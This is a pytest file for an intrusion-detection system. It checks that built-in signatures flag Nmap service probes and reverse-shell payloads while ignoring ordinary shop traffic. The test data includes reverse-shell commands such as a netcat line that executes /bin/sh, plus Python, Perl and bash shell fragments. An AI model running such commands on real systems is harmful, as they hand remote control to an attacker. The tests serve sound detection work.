"""
Tests for the built-in content rules that aren't web-attack rules: Nmap
service detection and reverse shells (app/signatures/default.json).
"""

from pathlib import Path

import pytest

from app.detection.rules import load_enabled_signatures
from app.services.matcher import SignatureMatcher
from app.services.parser import ParsedPacket

RULES_DIR = Path(__file__).resolve().parents[2] / "app" / "signatures"
RULES = {s.name: s for s in load_enabled_signatures(RULES_DIR)}


def packet(payload: str, dest_port: int = 8080) -> ParsedPacket:
    return ParsedPacket(
        timestamp=0.0,
        protocol="TCP",
        source_ip="10.0.0.1",
        source_port=40000,
        dest_ip="10.0.0.2",
        dest_port=dest_port,
        payload_text=payload,
        payload_hex="",
        payload_size=len(payload),
        flags="PA",
        icmp_type=None,
        icmp_code=None,
        raw_hex="",
    )


def fires(rule: str, payload: str) -> bool:
    return bool(SignatureMatcher().match_packet(packet(payload), [RULES[rule]]))


class TestNmapServiceDetection:
    @pytest.mark.parametrize(
        "payload",
        [
            "OPTIONS * HTTP/1.0\r\n\r\n",
            "HELP\r\n",
            "GET / HTTP/1.1\r\nUser-Agent: Mozilla/5.0 (compatible; Nmap Scripting Engine)\r\n\r\n",
        ],
    )
    def test_catches_nmap_probes(self, payload):
        assert fires("Nmap Service Detection", payload)

    @pytest.mark.parametrize(
        "payload",
        [
            "GET /menu HTTP/1.1\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0)\r\n\r\n",
            "OPTIONS /api/orders HTTP/1.1\r\nHost: shop\r\n\r\n",
        ],
    )
    def test_ignores_ordinary_requests(self, payload):
        assert not fires("Nmap Service Detection", payload)

    def test_declares_its_technique(self):
        assert RULES["Nmap Service Detection"].attck_ids == ["T1046"]


class TestReverseShellDetection:
    @pytest.mark.parametrize(
        "payload",
        [
            "nc -e /bin/sh 10.0.0.1 4444",
            "python -c 'import socket,subprocess,os;s=socket.socket()'",
            "perl -e 'use Socket;socket(S,PF_INET,SOCK_STREAM,0)'",
            "/bin/bash -i",
        ],
    )
    def test_catches_reverse_shells(self, payload):
        assert fires("Reverse Shell Detection", payload)

    @pytest.mark.parametrize(
        "payload",
        [
            "GET /menu?q=fish HTTP/1.1\r\nHost: shop\r\n\r\n",
            "Welcome to the shop. Our python course starts on Monday.",
        ],
    )
    def test_ignores_ordinary_traffic(self, payload):
        assert not fires("Reverse Shell Detection", payload)

    def test_declares_its_technique(self):
        assert RULES["Reverse Shell Detection"].attck_ids == ["T1059.004"]
